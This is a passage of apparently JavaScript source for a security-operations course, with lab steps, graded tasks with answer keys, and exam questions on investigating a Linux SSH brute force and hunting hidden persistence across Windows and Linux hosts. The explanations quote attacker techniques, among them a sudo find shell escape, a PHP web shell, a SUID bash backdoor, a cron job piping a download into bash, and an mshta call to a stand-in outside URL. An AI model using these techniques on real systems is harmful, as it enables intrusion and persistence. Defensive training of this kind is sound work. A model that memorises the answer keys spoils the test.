<li><strong>A shell on KST-WEB-01</strong> (Kestrel Terminal) as <code>analyst</code>, with sudo for incident response: the logs, <code>last</code>, <code>ausearch</code>, <code>journalctl</code>, <code>ps</code>, <code>ss</code>, <code>lsof</code>, <code>find</code>, the Wazuh alert file <code>/var/ossec/logs/alerts/alerts.json</code> and every user's bash history.</li>
<li><strong>Kestrel Search</strong> with the server's auth.log (<code>index=linux sourcetype=linux_secure</code>, fields such as <code>src</code> and <code>user</code>) and nginx access log (<code>index=web sourcetype=nginx:access</code>, fields such as <code>clientip</code>, <code>uri</code> and <code>status</code>).</li>
</ul>
<p>All times on this server are UTC (CST is UTC minus 6). Context: <code>jsmith</code> (10.10.40.12, Jordan Smith's IT workstation) and <code>svc_deploy</code> (the deployment job on 10.10.40.22) normally log on with SSH keys. A firewall change last month accidentally opened port 22 on 203.0.113.10 to the internet, and password logons were never disabled. The overnight MSSP closed the Wazuh brute-force alert as "internet brute force, blocked" and did not look further.</p>`,
        tools: [{ id: 'terminal', scenario: 'w07-linux-web01', label: 'Open a shell on KST-WEB-01' }],
        search: { datasets: ['w07-kst-web-01-auth', 'w07-kst-web-01-nginx-access'], query: 'index=linux sourcetype=linux_secure "Failed password" | stats count by src | sort - count', earliest: '02/22/2027:00:00:00', latest: '02/25/2027:00:00:00' },
        files: [
          { name: 'kst-web-01-auth.log', path: 'data/labs/w07/kst-web-01-auth.log', note: '/var/log/auth.log, 2027-02-22 to 2027-02-24, 5,501 lines (UTC). Searchable as index=linux sourcetype=linux_secure, and present on the server at /var/log/auth.log.' },
          { name: 'kst-web-01-nginx-access.log', path: 'data/labs/w07/kst-web-01-nginx-access.log', note: '/var/log/nginx/access.log, 2027-02-23 to 2027-02-24, 852 lines (UTC), combined format. Searchable as index=web sourcetype=nginx:access.' }
        ],
        steps: [
          { text: 'In Kestrel Search, count "Failed password" events per src, then list the accounts the top source guessed (| stats count by user) and note which really exist. Answer tasks 1 and 2.', min: 8 },
          { text: 'Search for "Accepted password" and read every event from the same source in the following hour: sudo COMMAND= lines, useradd, usermod. Answer tasks 3, 4 and 6.', min: 8 },
          { text: 'In the shell, check last -w, lastlog and /etc/passwd, then sudo cat /etc/sudoers.d/90-svc-deploy and grep COMMAND= /var/log/auth.log. Explain how svc_deploy\'s sudo rule gave the attacker root. Answer task 5.', min: 7 },
          { text: 'Read the Wazuh alerts (sudo grep \'"id":"5\' /var/ossec/logs/alerts/alerts.json) and match each to its auth.log line. Note which were below the queue threshold and which attacker actions file integrity monitoring could not see. Answer task 12.', min: 6 },
          { text: 'Read /etc/audit/rules.d/kestrel.rules, then run sudo ausearch -i with -k sudoers, -k rootcmd, -k perm_mod, -k webroot and -k cron. For each record note time, auid, uid and the file or command, in order. Answer tasks 7, 8 and 11.', min: 12 },
          { text: 'List SUID files with sudo find / -xdev -perm -4000 -type f 2>/dev/null and compare the odd one with sha256sum against /usr/bin/bash. Answer task 10.', min: 5 },
          { text: 'In Kestrel Search, find every request to the web shell in index=web and count them per clientip; note the first and last times and the request that returned 504. Answer task 9.', min: 6 },
          { text: 'Tie the live state to the web shell: ps auxf, sudo ss -tnp and sudo lsof -p on the reverse shell, then read the bash histories of svc_deploy and sysops and journalctl -u cron around 04:09 to 04:16 UTC on 2027-02-23.', min: 8 }
        ],
        tasks: [
          { q: 'What source IP ran the SSH brute force that succeeded?', accept: ['203.0.113.53'], hint: 'index=linux sourcetype=linux_secure "Failed password" | stats count by src | sort - count', explain: '203.0.113.53 produced far more failures than any other source, guessing non-existent names first and then two real accounts (root and svc_deploy), and is the only internet IP with an Accepted line.' },
          { q: 'How many "Failed password" lines in auth.log come from that IP?', accept: ['1318', '1,318'], hint: 'Kestrel Search: the count for that src. In the shell: grep "Failed password" /var/log/auth.log | grep -c " <the IP from task 1> " (spaces around it, so a longer IP that starts the same way is not counted).', explain: '1,318 failed attempts between 03:10:04 and 03:47:10 UTC on 2027-02-23. The other 49 "Failed password" lines in the file come from 12 low-volume internet scanners.' },
          { q: 'Which account did the attacker log on with?', accept: ['svc_deploy'], hint: 'index=linux "Accepted password" | table _time user src', explain: 'svc_deploy normally logs on with an SSH key from 10.10.40.22. At 03:47:12 UTC it logged on with a password from 203.0.113.53 after 566 failed guesses against that account.' },
          { q: 'At what time (UTC, HH:MM:SS) did the brute force succeed?', accept: ['03:47:12', '03:47:12 utc', '2027-02-23 03:47:12', 'feb 23 03:47:12'], hint: 'The Accepted password event from 203.0.113.53. Kestrel Search shows times in UTC.', explain: '03:47:12 UTC on 2027-02-23, which is 21:47:12 CST on Monday 2027-02-22.' },
          { q: 'Which program did the attacker run through sudo to get a root shell?', accept: ['find', '/usr/bin/find'], hint: 'grep COMMAND= /var/log/auth.log, then sudo cat /etc/sudoers.d/90-svc-deploy.', explain: 'svc_deploy may run /usr/bin/find as root with any arguments. "find . -exec /bin/sh -p ; -quit" runs a shell as root (a GTFOBins technique, T1548.003). The attacker checked with sudo -l first.' },
          { q: 'What is the name of the account the attacker created?', accept: ['sysops'], hint: 'index=linux useradd, or grep useradd /var/log/auth.log.', explain: 'sysops (UID 1004) was created at 03:55:02 UTC, given a password, added to the sudo group, and given NOPASSWD:ALL in /etc/sudoers.d/90-sysops (T1136.001).' },
          { q: 'In the auditd record for the write to /etc/sudoers.d/90-sysops, which login user does auid identify?', accept: ['svc_deploy', '1003', 'auid=svc_deploy', 'auid=1003'], hint: 'sudo ausearch -k sudoers -i', explain: 'The record shows uid=root but auid=svc_deploy. auid is set at logon and survives sudo, so it attributes the root action to the svc_deploy session (ses=14) that came from 203.0.113.53.' },
          { q: 'What is the full path of the web shell?', accept: ['/var/www/html/assets/img/thumb.php'], hint: 'sudo ausearch -k webroot -i, or grep -rl "system(" /var/www', explain: '/var/www/html/assets/img/thumb.php, a one-line PHP script that passes the c parameter to system(). It was written at 04:05:33 UTC by the root shell and handed to www-data seven seconds later (T1505.003).' },
          { q: 'How many requests were made to the web shell in the access log?', accept: ['9', 'nine'], hint: 'index=web followed by the web shell\'s file name from task 8, then | stats count by clientip', explain: 'Nine requests, all from 198.51.100.88: eight on 2027-02-23 from 14:02:17 to 14:19:55 UTC (the last one launched the reverse shell and returned 504) and one check at 01:58:03 UTC on 2027-02-24, minutes before the sysops SSH logon from the same IP.' },
          { q: 'What is the full path of the SUID backdoor?', accept: ['/var/tmp/.sysd'], hint: 'sudo find / -xdev -perm -4000 -type f 2>/dev/null, then sha256sum the odd one and /usr/bin/bash.', explain: '/var/tmp/.sysd is a copy of /usr/bin/bash (identical SHA-256) owned by root with the SUID bit set at 04:01:10 UTC. Running it with -p gives a root shell with no sudo log line, which is exactly what sysops did on 2027-02-24 (T1548.001).' },
          { q: 'What is the full path of the cron persistence file?', accept: ['/etc/cron.d/nginx-cache'], hint: 'sudo ausearch -k cron -i, or ls -la /etc/cron.d', explain: '/etc/cron.d/nginx-cache runs curl against pkg-mirror.test and pipes the result into bash as root every 15 minutes (T1053.003). It also explains the new :00, :15, :30 and :45 root cron sessions in auth.log from 04:15 UTC onward.' },
          { q: 'Which Wazuh rule ID fired when the new account was created?', accept: ['5902'], hint: 'sudo grep sysops /var/ossec/logs/alerts/alerts.json', explain: 'Rule 5902, "New user added to the system", level 8, at 03:55:02 UTC. It reached the queue but was not worked until Wednesday, while the level 3 alerts for the successful logon (5715) and the sudo to root (5402) never reached the queue at all.' }
        ]
      },
      check: { questions: [
        { q: 'An analyst investigating a Rocky Linux server wants the SSH logon failures. Which file should they read?', options: ['/var/log/auth.log', '/var/log/secure', '/var/log/wtmp', '/etc/shadow'], answer: 1, explain: 'RHEL-family systems such as Rocky and Alma write authentication events to /var/log/secure. Debian and Ubuntu use /var/log/auth.log. wtmp holds sessions for the last command, not failures.' },
        { q: 'auth.log shows 900 "Failed password for invalid user" lines from one IP, followed by "Accepted password for svc_web" from the same IP. What should the analyst do FIRST?', options: ['Close the alert as a blocked brute force, because nearly all the attempts failed', 'Treat svc_web as compromised and investigate what the session did', 'Block the IP at the firewall and take no further action on the server', 'Reset every user password on the server, then close the alert as handled'], answer: 1, explain: 'A success after a brute force means the attacker got in. The priority is to establish what the session did (sudo, account changes, files) and scope the impact. Blocking the IP alone does nothing about access already gained.' },
        { q: 'An auditd SYSCALL record shows uid=root euid=root auid=jsmith. What does this tell the analyst?', options: ['jsmith\'s account was renamed to root, so both IDs now point to the same account', 'The action ran as root, but the person who logged on was jsmith and then used sudo or su', 'auditd failed to record the real user, so the auid value in this record cannot be trusted', 'root logged on directly over SSH and then switched to jsmith to hide the session'], answer: 1, explain: 'auid is the login UID, set at logon and kept through sudo and su. uid and euid show the privileges the process ran with. Together they attribute a root action to the human account.' },
        { q: 'Which auditd rule records every write or attribute change to the sudoers drop-in directory?', options: ['-w /etc/sudoers.d/ -p wa -k sudoers', '-w /etc/sudoers.d/ -p r -k sudoers', '-a never,exit -S execve -k sudoers', '-w /var/log/sudo -p x -k sudoers'], answer: 0, explain: 'A watch (-w) on the directory with permissions w (write) and a (attribute change) records file creation, modification, chmod and chown. -p r would record reads only, and a never rule records nothing.' },
        { q: 'A server\'s sudoers file contains: deploy ALL=(root) NOPASSWD: /usr/bin/vim. What is the risk?', options: ['None, because vim is only a text editor and cannot start other programs', 'deploy can edit root-owned files but has no way to get an interactive shell', 'deploy effectively has full root, because vim can run shell commands', 'deploy can only read root-owned files, since NOPASSWD removes write rights'], answer: 2, explain: 'vim can launch a shell (for example :!sh), and through sudo that shell runs as root. Allowing sudo on programs that can spawn shells, as catalogued by GTFOBins, is equivalent to granting full root.' },
        { q: 'find / -perm -4000 returns /dev/shm/.x, and its hash matches /usr/bin/bash. What has the analyst found?', options: ['A normal binary placed there by the package manager', 'A SUID copy of bash that gives any user a root shell with -p', 'A deleted log file still held open by bash', 'A cron helper that runs scripts as root'], answer: 1, explain: 'A root-owned SUID copy of a shell in a world-writable location is a privilege escalation backdoor (T1548.001). Running it with -p keeps the root effective UID, and no sudo log line is produced.' },
        { q: 'The nginx access log shows repeated GET requests to /uploads/avatar.php?cmd=whoami from one IP, and ps shows www-data running /bin/sh. What is the MOST likely explanation?', options: ['A misconfigured image thumbnail service', 'A web shell in the upload directory', 'A search engine crawler', 'A failed brute force'], answer: 1, explain: 'A script in an upload folder receiving command-like parameters, combined with the web server account spawning a shell, is the signature of a web shell (T1505.003).' },
        { q: 'An analyst runs last and sees "svc_back pts/0 203.0.113.51". Why is the name cut short?', options: ['The account name was changed by the attacker to hide the real service account', 'last truncates user names to 8 characters by default; last -w shows the full name', 'wtmp is corrupted, so last prints only the first eight bytes of each record', 'The session was a failed logon, and last always shortens the user names of failed sessions'], answer: 1, explain: 'last uses a fixed-width column and shortens long names. last -w prints full user names and domains. It is a display limit, not tampering.' },
        { q: 'A new file appeared in /var/www/html at 10:20 UTC, but Wazuh raised no file integrity alert. What is the MOST likely reason?', options: ['Wazuh does not support Linux agents, so the server had no file integrity monitoring at all', 'The default syscheck directories do not include /var/www, so the web root was never monitored', 'The file was too small to hash, so syscheck skipped it during the scheduled integrity scan', 'File integrity monitoring only works on Windows hosts, where it reads the NTFS change journal'], answer: 1, explain: 'Wazuh FIM watches /etc, /usr/bin, /usr/sbin, /bin, /sbin and /boot by default and scans every 12 hours. Web roots and temporary directories must be added deliberately, ideally with real-time monitoring.' },
        { q: 'Which line in /etc/cron.d/ runs a command as root every 15 minutes?', options: ['15 * * * * root /opt/x.sh', '*/15 * * * * root /opt/x.sh', '* */15 * * * root /opt/x.sh', '0 0 15 * * root /opt/x.sh'], answer: 1, explain: '*/15 in the minute field means every 15 minutes. "15 * * * *" runs once an hour at minute 15, "* */15" runs every minute of every 15th hour, and "0 0 15 * *" runs once a month.' }
      ] },
      submit: {
        prompt: 'Write the incident ticket for KST-WEB-01. Include a summary; a timeline from the first brute-force attempt to the sysops logon on 2027-02-24, with times in UTC and CST and the log source for each entry; every persistence and backdoor mechanism with its path and ATT&CK ID; how the attacker went from svc_deploy to root; what data may have left the server; the detection gaps that let this sit for a day (Wazuh levels, FIM paths, MSSP closure); and your containment and hardening recommendations.',
        minWords: 220,
        rubric: ['Timeline is complete and ordered, with both time zones and a source for each entry', 'All persistence and backdoors listed: sysops account and sudoers file, SUID copy, web shell, cron file, live reverse shell', 'Privilege escalation path explained (sudo on find) with the auid evidence', 'Detection gaps identified specifically', 'Containment and hardening steps are concrete (disable password SSH, close port 22 to the internet, fix sudoers, add FIM paths, rotate credentials)']
      }
    },
    {
      n: 4,
      title: 'Scenario "Hide and seek"',
      summary: 'Find all 4 persistence mechanisms across 10 hosts in Kestrel EDR without tipping off the attacker, then run the containment window.',
      learn: { html: `
<p>By Thursday 2027-02-25 the SOC knows the attacker held Jordan Smith's admin account <code>adm_jsmith</code> for at least five days. Dana Whitfield has scheduled a coordinated containment for Friday at 06:00 CST: every known foothold removed in the same 15 minutes, followed by a reset of every credential the attacker touched. Before then, Marcus Chen wants one more sweep. Experienced intruders plant <strong>backup persistence</strong> on hosts that have nothing to do with their main objective, so that when the defenders clean up, a quiet door stays open. Today you hunt for those doors without letting the attacker know you are looking.</p>

<h4>Why "without tipping off" matters</h4>
<p>An attacker with live access watches for signs of discovery: a beacon that stops answering, a file that disappears, a password that suddenly fails, a domain that gets blocked. When they see one, they react. Typical reactions are to switch to a backup channel you have not found, to speed up data theft, to deploy ransomware early, or to wipe logs. Every one of those is worse for Kestrel than a few more hours of careful investigation.</p>
<p>This is why containment is planned, not improvised. Removing persistence host by host as you find it is called <strong>whack-a-mole</strong>: each removal teaches the attacker what you can see, and they move to what you cannot. The alternative is to scope fully, then evict everywhere at once.</p>
<table>
<tr><th>Action</th><th>Risk of tipping off</th><th>Why</th></tr>
<tr><td>Read-only Velociraptor hunt with sensible CPU limits</td><td>Low</td><td>Looks like normal agent activity; changes nothing on the host</td></tr>
<tr><td>Searching EDR telemetry and the SIEM</td><td>None</td><td>Happens entirely on Kestrel's servers</td></tr>
<tr><td>Hash lookup on VirusTotal</td><td>Low</td><td>A hash search does not reveal Kestrel; uploading the file can, because attackers watch for their samples</td></tr>
<tr><td>Isolating one host, killing a process, deleting a file</td><td>High</td><td>The attacker sees the beacon or foothold vanish</td></tr>
<tr><td>Resetting one compromised password early</td><td>High</td><td>The attacker's next logon fails</td></tr>
<tr><td>Browsing to the attacker's domain from a Kestrel IP</td><td>High</td><td>The attacker's server logs show a visit from Kestrel's egress address, 203.0.113.5</td></tr>
<tr><td>Asking the user "did you click something?" by email</td><td>Medium</td><td>If the mailbox is compromised, the attacker reads the question</td></tr>
</table>
<p>None of this means you never act fast. If data is actively leaving or ransomware is starting, you contain immediately and accept the cost. The decision belongs to the incident lead, and your job is to give them a complete picture quickly.</p>

<h4>Hunting for backup persistence</h4>
<p>Backup persistence tends to differ from the attacker's primary mechanism. In Monday's case the primary footholds were a service, a Run key and a scheduled task. A sensible attacker hides the spare in a place the defenders did not check last time, which usually means the less-watched mechanisms: WMI subscriptions, COM hijacks, startup folder shortcuts, Linux timers and SSH keys. So you hunt every mechanism on every host, not just the ones you found before.</p>
<table>
<tr><th>Mechanism</th><th>Fleet hunt</th><th>What makes an entry suspicious</th></tr>
<tr><td>Run keys, startup folder, tasks, services, IFEO</td><td>Windows.Sysinternals.Autoruns</td><td>Not verified; LOLBin with a URL or a user-folder DLL in the Launch String; new Time; not on the approved list</td></tr>
<tr><td>WMI subscriptions</td><td>Windows.Persistence.PermanentWMIEvents</td><td>Any consumer other than the default SCM Event Log Consumer</td></tr>
<tr><td>COM hijacks</td><td>A registry glob over <code>HKEY_USERS\\*\\Software\\Classes\\CLSID\\*\\InprocServer32</code></td><td>A per-user CLSID that also exists in HKLM, pointing to a DLL in a user-writable folder</td></tr>
<tr><td>Cron</td><td>Linux.Sys.Crontab</td><td>Root jobs that download, decode or run from hidden paths; files not owned by a known package or team</td></tr>
<tr><td>systemd timers and services</td><td>A timer listing (Kestrel uses a small custom artifact that wraps <code>systemctl list-timers --all</code>)</td><td>Units in <code>/etc/systemd/system</code> that nobody owns, executables in hidden directories, recent modification times</td></tr>
<tr><td>SUID files</td><td>Linux.Sys.SUID</td><td>Anything outside the standard list, especially in temporary or home directories</td></tr>
</table>
<p>Autoruns does not list every per-user COM registration, which is why COM hijacks need their own registry hunt. Most per-user CLSIDs on a Kestrel laptop belong to OneDrive, which installs per user and registers its shell extensions under HKCU with no HKLM counterpart. That is normal. What is not normal is a per-user entry that <em>overrides</em> a CLSID Windows already registers in HKLM, because that is the only reason to create one.</p>

<h4>Working the decoys</h4>
<p>Every real environment is full of things that look bad and are not: unsigned in-house software, IT scripts launched by PowerShell, admin tools in a startup folder, vendor timers on servers. Rule them out with evidence, not instinct. Check each candidate against the approved software list and the change records, and ask whether it appears on many hosts (deployed software) or just one (planted). Write down why you dismissed it. A dismissed decoy with a reason is as valuable in the ticket as a finding, because the next analyst will not have to check it again.</p>

<h4>Choosing the right response action</h4>
<p>When the eviction window opens, each foothold needs the action that actually stops it, and the evidence has to be preserved first. An EDR gives you four tools, and each fits a different kind of persistence:</p>
<table>
<tr><th>Action</th><th>Use it when</th><th>Why it can fail</th></tr>
<tr><td>Collect triage package</td><td>Always, before anything else changes on the host</td><td>It never fails, but skipping it loses the timeline</td></tr>
<tr><td>Isolate host (Disconnect from network)</td><td>A workstation or laptop whose implant talks out, while IT removes the persistence</td><td>Isolating a critical server (ERP database, domain controller) stops the business; contain those with targeted removal and perimeter blocks instead</td></tr>
<tr><td>Quarantine file</td><td>The payload is its own executable (a timer's binary, a dropped service EXE)</td><td>The EDR refuses protected Windows files. When the payload is a signed LOLBin (mshta, rundll32) or a DLL loaded into Explorer, there is no file of the attacker's to quarantine from the process tree</td></tr>
<tr><td>Kill process</td><td>A one-off malicious process with no persistence behind it</td><td>A timer, WMI subscription or COM hijack simply starts it again; killing Explorer to stop a COM hijack just restarts Explorer with the same DLL</td></tr>
</table>
<p>The persistence entries themselves (the WMI filter, consumer and binding; the timer and service units; the HKCU CLSID key; the startup shortcut) are removed by IT or Tier 2 with scripts in the same window, and the stolen account is reset last, once every door is shut.</p>

<h4>From findings to a timeline</h4>
<p>Each finding carries a time: the Autoruns Time column (CST on Kestrel workstations), a registry key's LastWriteTime, a unit file's modification time (UTC on Linux servers). Convert them all to one time zone before you sort. When several hosts were changed within minutes of each other, you are looking at one operator working through a list, and the gap before and after tells you when they had access. That timeline is this week's portfolio piece.</p>
<div class="callout"><strong>Exam tip:</strong> when a question asks what to do before eradication in a multi-host compromise, the answer is usually to finish scoping and coordinate removal across all affected systems at the same time. Answers that remove one artifact immediately, or that alert the attacker (blocking a single IP, resetting one account, messaging a possibly compromised user), are the distractors.</div>
` },
      lab: {
        title: 'Hide and seek: four planted mechanisms on 10 hosts, then the containment window',
        intro: `<p><strong>Part 1, Thursday 2027-02-25, 10:30 CST.</strong> Kestrel EDR (scenario: Hide and seek) holds the telemetry and the autostart inventory of the 10 hosts where <code>adm_jsmith</code> logged on in the past 10 days: seven workstations and laptops, KST-SQL-01, and the two Linux servers KST-ELASTIC-01 and KST-SPLUNK-01. Exactly <strong>four</strong> malicious persistence mechanisms are hidden there, on four different hosts. Everything else is Windows, standard Ubuntu, or on the approved list below. Hunt with the Persistence search scope (a fleet-wide autoruns hunt, including WMI, per-user COM, systemd timers, cron and SUID), each host's Persistence tab, Event Search, IP and hash pivots, and each host's Remote Shell tab (<code>reg query</code>, <code>dir</code>, <code>ls -la</code>, <code>cat</code>).</p>
<p>Part 1 rules: read-only. No isolation, kills, quarantine or password resets, and no visits to attacker infrastructure. The console records every action you take.</p>
<p><strong>Part 2, Friday 2027-02-26, 06:00 CST.</strong> Dana's coordinated containment window opens. The containment console holds the four hosts from your findings. Preserve evidence first, then take the response actions the plan calls for, and read what each action actually does.</p>
<p>How to answer: sort your four findings by host name, A to Z, and call them Finding 1 to Finding 4. For the name, give the value name for a Run key, the task or service name, the consumer name for WMI, the .lnk file name for a startup folder, the DLL file name for a COM hijack, the cron file name, or the timer unit name.</p>`,
        tools: [
          { id: 'edr', scenario: 'w07-hide-and-seek', label: 'Part 1: Hide and seek hunt (Kestrel EDR)' },
          { id: 'edr', scenario: 'w07-containment', label: 'Part 2: Friday containment console (Kestrel EDR)' }
        ],
        data: `<h4>Approved software and IT automation (from the Kestrel CMDB)</h4>
<table>
<tr><th>Item</th><th>Where</th><th>Note</th></tr>
<tr><td>KestrelERP client: ErpUpdate.exe (HKLM Run value ErpClientUpdate) and ErpShellExt.dll (per-user COM)</td><td>Finance and Purchasing PCs</td><td>Vendor does not code-sign its binaries</td></tr>
<tr><td>\\Kestrel\\IT\\InventoryAgent scheduled task (PowerShell, script on NETLOGON)</td><td>All Windows hosts</td><td>IT asset inventory, CHG-1874</td></tr>
<tr><td>PuTTY Pageant in the startup folder</td><td>IT staff PCs</td><td>Loads SSH keys for Linux administration</td></tr>
<tr><td>OneDrive per-user COM registrations (FileSyncShell64.dll, FileCoAuthLib64.dll)</td><td>All user PCs</td><td>Installed per user under AppData\\Local\\Microsoft\\OneDrive</td></tr>
<tr><td>/etc/cron.d/elastic-curator and elasticsearch-snapshot.timer</td><td>KST-ELASTIC-01</td><td>Index maintenance and nightly snapshots, CHG-1702</td></tr>
<tr><td>/etc/cron.d/splunk-backup and splunk-diag-cleanup.timer</td><td>KST-SPLUNK-01</td><td>Backups and diag cleanup, CHG-1655</td></tr>
</table>`,
        steps: [
          { text: 'Read the rules, the answer format and the approved list. Open the Part 1 console and look at the host list and its four detections (all decoys you can rule out with evidence).', min: 4 },
          { text: 'Search the Persistence scope for entries whose signer is not verified (NOT signer:"(Verified)*") and rule each one in or out against the approved list.', min: 6 },
          { text: 'Search the Persistence scope for Startup-folder locations and for the Tasks, WMI and Image Hijacks categories. Read each launch string for LOLBins with URLs or user-folder DLLs.', min: 8 },
          { text: 'Search category:COM and compare each per-user DLL with the HKLM registration shown in its launch string; confirm the suspicious one with reg query on both keys in the Remote Shell tab.', min: 6 },
          { text: 'On the two Linux servers, compare systemd timers, cron files and SUID entries with each other and with the approved list; read the unit files with ls -la and cat in the Remote Shell tab.', min: 7 },
          { text: 'For each finding, pivot on its IP or hash and search logons from 10.10.30.57 to confirm when it was planted. Convert every time to UTC and note the pattern. Answer tasks 1 to 8.', min: 9 },
          { text: 'Part 2: open the containment console. Collect a triage package from each of the four hosts, then take the actions the console\'s plan lists for each host (network disconnection, quarantine from the Storyline tab, or neither). Use Advance clock and read each host\'s Network tab and the Activity page. Answer tasks 9 to 11.', min: 12 }
        ],
        tasks: [
          { q: 'Finding 1 (first host in A to Z order): which host?', accept: ['KST-ELASTIC-01', 'KST-ELASTIC-01.corp.kestrelmfg.example'], hint: 'Persistence scope: category:"systemd timers" AND location:/etc/systemd/system/*', explain: 'KST-ELASTIC-01 has elastic-metrics.timer in /etc/systemd/system, which is not on the approved list (only elasticsearch-snapshot.timer is). It is a systemd timer (T1053.006) that fires 5 minutes after boot and every 30 minutes after that, which survives reboots exactly like a cron job.' },
          { q: 'Finding 1: what is the name of the persistence entry?', accept: ['elastic-metrics.timer', 'elastic-metrics', '/etc/systemd/system/elastic-metrics.timer'], hint: 'For a timer, give the unit name.', explain: 'elastic-metrics.timer activates elastic-metrics.service, which runs /usr/local/lib/.cache/emetrics --sync: a binary in a hidden directory, owned by no package, with a name chosen to blend in with the Elastic stack. The unit file was written at 03:12:40 UTC on 2027-02-21.' },
          { q: 'Finding 2: which host?', accept: ['KST-HR-WS-009', 'KST-HR-WS-009.corp.kestrelmfg.example'], hint: 'Persistence scope: location:*\\Startup', explain: 'KST-HR-WS-009 has a startup folder shortcut for lmorris that launches mshta.exe against an outside URL. A shortcut in the user\'s Startup folder (T1547.001) runs at every logon; its image is mshta.exe, a signed LOLBin, so the "Hide Microsoft-signed entries" filter hides it.' },
          { q: 'Finding 2: what is the name of the persistence entry?', accept: ['OneNote Sync.lnk', 'OneNote Sync'], hint: 'For a startup folder, give the .lnk file name.', explain: '"OneNote Sync.lnk" runs mshta.exe https://stat-collector.example/o.hta. OneNote has no reason to start an HTML Application from an outside site. Time 21:03 CST on 2027-02-20, which is 03:03 UTC on 2027-02-21. The other startup shortcut in the hunt, Pageant.lnk on KST-IT-WS-002, is approved.' },
          { q: 'Finding 3: which host?', accept: ['KST-LT-0342', 'KST-LT-0342.corp.kestrelmfg.example'], hint: 'Persistence scope: category:COM. Read the HKLM registration in each launch string.', explain: 'KST-LT-0342 is the only host with a per-user CLSID that overrides an existing HKLM registration: COM hijacking (T1546.015). Windows reads the HKCU registration first, so any process that loads this CLSID for tbaker, Explorer included, now loads the attacker\'s DLL instead of the system one.' },
          { q: 'Finding 3: what is the file name of the DLL?', accept: ['themeui64.dll', 'C:\\Users\\tbaker\\AppData\\Roaming\\Microsoft\\Windows\\Themes\\themeui64.dll'], hint: 'The image of that persistence entry.', explain: 'C:\\Users\\tbaker\\AppData\\Roaming\\Microsoft\\Windows\\Themes\\themeui64.dll, while HKLM points the same CLSID to %SystemRoot%\\system32\\windows.storage.dll. The key was written at 02:51:08 UTC on 2027-02-21. The other non-OneDrive COM row, ErpShellExt.dll on KST-FIN-WS-003, is approved, dates from November 2026, and has no HKLM counterpart.' },
          { q: 'Finding 4: which host?', accept: ['KST-SQL-01', 'KST-SQL-01.corp.kestrelmfg.example'], hint: 'Persistence scope: category:WMI AND NOT entry:"SCM Event Log Consumer"', explain: 'KST-SQL-01 is the only host with a WMI consumer other than the Windows default: a permanent WMI event subscription (T1546.003) whose filter fires every hour at minute 30, bound to a CommandLineEventConsumer that runs as SYSTEM. Its Storyline shows rundll32.exe under WmiPrvSE.exe every hour.' },
          { q: 'Finding 4: what is the name of the persistence entry?', accept: ['PerfCounterSync'], hint: 'For WMI, give the consumer name.', explain: 'PerfCounterSync runs rundll32.exe C:\\ProgramData\\Microsoft\\Crypto\\RSA\\perfsync.dll,Sync. It was registered at 02:58 UTC on 2027-02-21. All four mechanisms were planted between 02:51 and 03:13 UTC on 2027-02-21, each right after an adm_jsmith network logon from 10.10.30.57: one operator, one 22-minute session.' },
          { q: 'Part 2: in the triage package you collected from KST-ELASTIC-01, which file lists the systemd timers?', accept: ['live/systemctl-list-timers.txt', 'systemctl-list-timers.txt', 'systemctl-list-timers'], hint: 'Collect triage package on the host\'s Remote Shell tab, then expand the file list. Look under live/.', explain: 'live/systemctl-list-timers.txt is the saved output of systemctl list-timers --all at collection time. Together with the unit files in /etc/systemd/system it preserves the timer, its schedule and the binary it ran before anything is quarantined or deleted. Collect first, then contain.' },
          { q: 'Part 2: after you disconnect the Finding 3 laptop from the network, what does the Status column of its Network tab show for its next outbound beacon?', accept: ['Blocked (disconnected)', 'blocked disconnected', 'blocked', 'Blocked (isolated)', 'blocked isolated'], hint: 'Disconnect the host from the network, use Advance clock past the next beacon (every 15 minutes), then open the Network tab and read the Status column.', explain: 'Blocked (disconnected). The COM-hijacked DLL inside explorer.exe keeps trying to beacon every 15 minutes, and isolation stops every attempt while the sensor channel stays up. Killing explorer.exe would not have worked: Windows restarts the shell and the hijacked CLSID loads the DLL again. The laptop stays isolated until IT deletes the HKCU CLSID key and the DLL.' },
          { q: 'Part 2: name a host among the four that the plan keeps online, so you contain it without network isolation.', accept: ['KST-SQL-01', 'KST-SQL-01.corp.kestrelmfg.example', 'KST-ELASTIC-01', 'KST-ELASTIC-01.corp.kestrelmfg.example'], hint: 'Read the containment notice and plan, check each host\'s criticality, and read what the Disconnect from network dialog warns you about.', explain: 'KST-SQL-01 is the host the containment notice names: a critical server that runs the KestrelERP database for both plants, so isolating it stops ERP. Its payload runs through rundll32.exe, a protected Windows binary the EDR will not quarantine, so it is contained by removing the PerfCounterSync filter, consumer and binding, deleting perfsync.dll, and blocking 203.0.113.149 at the firewall, all inside the same window. KST-ELASTIC-01 is also accepted: it is not isolated either, because quarantining the timer payload contains it while IT removes the timer and service units in the same window.' }
        ]
      },
      check: { title: 'Week 7 exam', questions: [
        { q: 'A standard user with no admin rights wants code to run at each of their logons. Which location can they write to without elevation?', options: ['HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'HKLM\\SYSTEM\\CurrentControlSet\\Services', 'Image File Execution Options'], answer: 1, explain: 'HKCU belongs to the user and is writable without elevation. HKLM Run, services and IFEO all require administrative rights, so finding one of those tells you the attacker had elevation.' },
        { q: 'EDR shows rundll32.exe running C:\\ProgramData\\x\\a.dll,Run as SYSTEM, with WmiPrvSE.exe as its parent, at a regular interval. Which persistence mechanism is MOST likely?', options: ['Registry Run key under HKLM that starts the DLL at every logon', 'WMI event subscription with a command-line consumer', 'Startup folder shortcut in the All Users profile', 'Winlogon Shell value that appends rundll32 to explorer.exe'], answer: 1, explain: 'Command-line consumers of permanent WMI subscriptions run as SYSTEM and appear as children of WmiPrvSE.exe. A Run key or startup shortcut would run in the user session under explorer.exe.' },
        { q: 'In Autoruns, a scheduled task row is highlighted yellow. What does that mean?', options: ['The entry is signed by Microsoft', 'The file the entry points to cannot be found', 'VirusTotal reports detections', 'The entry was created in the last 24 hours'], answer: 1, explain: 'Yellow means the target file does not exist. That can be a broken uninstall, or a malicious entry whose payload was quarantined. Investigate it either way.' },
        { q: 'A signed engineering application in C:\\Tools\\CAD\\ loads version.dll from its own folder. The DLL is unsigned and was written yesterday; the real version.dll is in System32. What is this?', options: ['Normal application behavior', 'DLL search-order hijacking', 'COM hijacking', 'Process hollowing'], answer: 1, explain: 'Windows searches the application\'s own folder before System32 for many DLLs. Placing a malicious DLL with a system name next to a legitimate program is DLL search-order hijacking (T1574.001). Sysmon event 7 shows the load.' },
